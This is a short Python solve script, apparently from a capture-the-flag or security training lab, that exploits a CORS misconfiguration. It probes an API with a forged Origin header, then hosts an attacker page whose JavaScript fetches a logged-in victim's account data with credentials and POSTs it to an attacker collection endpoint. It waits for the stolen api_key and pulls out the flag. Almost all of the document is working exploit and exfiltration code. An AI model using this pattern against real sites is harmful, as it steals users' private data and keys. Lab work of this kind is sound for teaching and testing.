"""34 CORS misconfiguration: the API reflects any Origin and allows credentials, so a page
on another origin can read the logged-in victim's data."""
import requests
from common import BASE, ATTACKER, step, show, host_page, admin_bot, wait_for_log, reset_attacker, find_flag, done

reset_attacker()
API = f"{BASE}/cors/api/account"

step("Probe with an arbitrary Origin header")
r = requests.get(API, headers={"Origin": "http://evil.example"})
for h in ["Access-Control-Allow-Origin", "Access-Control-Allow-Credentials"]:
    show(h, r.headers.get(h))
step("Origin is reflected + credentials allowed -> exploitable from any page")

page = f"""<script>
fetch("{API}", {{credentials: "include"}})
  .then(r => r.text())
  .then(t => fetch("{ATTACKER}/collect", {{method: "POST", body: t}}));
</script>"""
url = host_page("cors.html", page)
show("attacker page", url)
show("bot", admin_bot("34", url))
hit = wait_for_log(lambda e: "api_key" in e["body"])
show("exfil", hit)
done(find_flag(str(hit)))
